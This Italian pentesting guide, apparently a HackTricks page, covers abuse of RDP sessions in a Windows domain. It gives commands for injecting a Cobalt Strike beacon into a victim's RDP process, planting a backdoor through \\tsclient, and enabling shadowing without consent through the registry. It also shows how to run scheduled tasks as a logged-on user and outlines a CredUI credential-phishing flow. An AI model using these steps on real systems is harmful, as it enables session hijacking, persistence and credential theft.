# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>Abuso delle sessioni RDP

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>Iniezione di processi RDP

Se il **gruppo esterno** ha **accesso RDP** a un **computer** nel dominio corrente, un aggressore che compromette quel computer può aspettare che un membro del gruppo si connetta.

Quando l'utente si connette tramite RDP, l'**aggressore può passare alla sessione di quell'utente** e abusare dei suoi privilegi nel dominio esterno.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

Consulta **altri modi per sottrarre sessioni con altri strumenti** [**in questa pagina.**](../../network-services-pentesting/pentesting-rdp.md#session-stealing)

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>Relay di autenticazione tra sessioni

Una **sessione console o RDP attiva** appartenente a un utente di un altro dominio è un indizio utile anche quando si dispone di una shell con privilegi inferiori sullo stesso host. L'attivazione DCOM tra sessioni può indurre un server COM adatto, in quella sessione interattiva, ad autenticarsi; strumenti come RemotePotato0 o KrbRelay possono acquisire o inoltrare tale autenticazione. L'utente connesso non deve necessariamente essere un amministratore di dominio: per un ulteriore passaggio può bastare un diritto di directory con ambito limitato, ad esempio il permesso di leggere la password gestita di un gMSA.<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

Inizia dall'ID e dall'identità della sessione ottenuti con `query user`, `qwinsta` o dall'inventario delle sessioni esistente di winPEAS. Considerali **possibili candidati**, non una prova dell'esistenza di un percorso di relay. Sono rilevanti la classe COM, i relativi livelli di impersonificazione e autenticazione, l'accessibilità della sessione, il routing firewall/OXID, le protezioni del protocollo di destinazione e i diritti effettivi dell'entità connessa. KrbRelay documenta esempi di LDAP, HTTP, SMB e NTLM tra sessioni, ma questi percorsi dipendono dalla versione e dalla configurazione. Il channel binding LDAP è un altro ostacolo al relay lato destinazione. In particolare, il progetto RemotePotato0 segnala che lo scenario di exploit originale da RPC a LDAP è stato corretto nel 2022; non dedurre il successo di un relay LDAP dalla sola presenza di una sessione visibile.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

Se un utente accede tramite **RDP a un computer** dove un **aggressore** lo sta **aspettando** , l'aggressore potrà **iniettare un beacon nella sessione RDP dell'utente** e, se la **vittima ha montato la propria unità** durante l'accesso tramite RDP, l'**aggressore potrà accedervi**.

In questo caso potresti semplicemente **compromettere** il **computer originale** **della vittima** scrivendo una **backdoor** nella **cartella di avvio**.

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## Shadow RDP

Se sei **amministratore locale** su un host in cui la vittima ha già una **sessione RDP attiva**, potresti riuscire a **visualizzare o controllare il desktop senza sottrarre la password o eseguire il dump di LSASS**.<sup>[[1]](#references)</sup>

Ciò dipende dai criteri di **shadowing dei Servizi Desktop remoto** archiviati in:<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

Valori interessanti:

- `0`: Disabled
- `1`: `EnableInputNotify` (controllo, approvazione dell'utente richiesta)
- `2`: `EnableInputNoNotify` (controllo, **nessuna approvazione dell'utente**)
- `3`: `EnableNoInputNotify` (solo visualizzazione, è richiesta l’approvazione dell’utente)
- `4`: `EnableNoInputNoNotify` (solo visualizzazione, **nessuna approvazione dell’utente**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

È particolarmente utile quando un utente con privilegi, connesso tramite RDP, ha lasciato aperti un desktop sbloccato, una sessione di KeePass, una console MMC, una sessione del browser o una shell di amministrazione.

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>Attività pianificate con l’utente connesso

Se sei **amministratore locale** e l’utente di destinazione **ha attualmente una sessione aperta**, Utilità di pianificazione può avviare codice **come quell’utente senza la sua password**.<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

Questo trasforma la sessione di accesso già esistente della vittima in un mezzo per eseguire codice:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- Se l’utente **non ha una sessione aperta**, in genere Windows richiede la password per creare un’attività che venga eseguita con il suo account.
- Se l’utente **ha una sessione aperta**, l’attività può riutilizzare il contesto di accesso esistente.
- È un modo pratico per eseguire azioni GUI o avviare file binari all’interno della sessione della vittima senza intervenire su LSASS.

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>Abuso dei prompt CredUI dalla sessione della vittima

Una volta che puoi eseguire codice **all’interno del desktop interattivo della vittima** (ad esempio tramite **Shadow RDP** o **un’attività pianificata eseguita con l’account dell’utente**), puoi visualizzare un **vero prompt delle credenziali di Windows** usando le API CredUI e raccogliere le credenziali immesse dalla vittima.<sup>[[1]](#references)</sup>

API pertinenti:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

Flusso tipico:

1. Avviare un file binario nella sessione della vittima.
2. Visualizzare un prompt di autenticazione del dominio con il marchio del dominio corrente.
3. Estrarre il buffer di autenticazione restituito.
4. Convalidare le credenziali fornite e, facoltativamente, continuare a mostrare il prompt finché non vengono immesse credenziali valide.

È utile per il **phishing sul sistema locale** , perché il prompt viene generato dalle API standard di Windows anziché da un falso modulo HTML.

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>Richiesta di un PFX nel contesto della vittima

Lo stesso meccanismo delle **attività pianificate eseguite con l’account dell’utente** può essere usato per richiedere un **certificato/PFX come vittima connessa**. Il certificato può poi essere usato per l’**autenticazione AD** con l’account dell’utente, evitando del tutto il furto della password.<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

Procedura generale:

1. Ottenere i **privilegi di amministratore locale** su un host in cui la vittima ha una sessione aperta.
2. Eseguire la logica di registrazione/esportazione come vittima usando un’**attività pianificata**.
3. Esporta il **PFX** risultante.
4. Usa il PFX per l'autenticazione AD tramite PKINIT / certificato.

Consulta le pagine AD CS per ulteriori informazioni sugli abusi:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [SensePost - Dalle reti piatte ai domini blindati con modelli di suddivisione in livelli](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – opzioni di sessione shadow di `mstsc`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec - PR n. 465 del plugin Shadow RDP](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec - modulo schtask_as](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec - PR n. 908: richiesta di PFX tramite attività pianificata](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 - attivazione DCOM tra sessioni e limitazioni attuali](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay - esempi di relay tra sessioni e requisiti CLSID](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft - comando query session](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft - attributo ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft - protezione dal relay e binding del canale LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
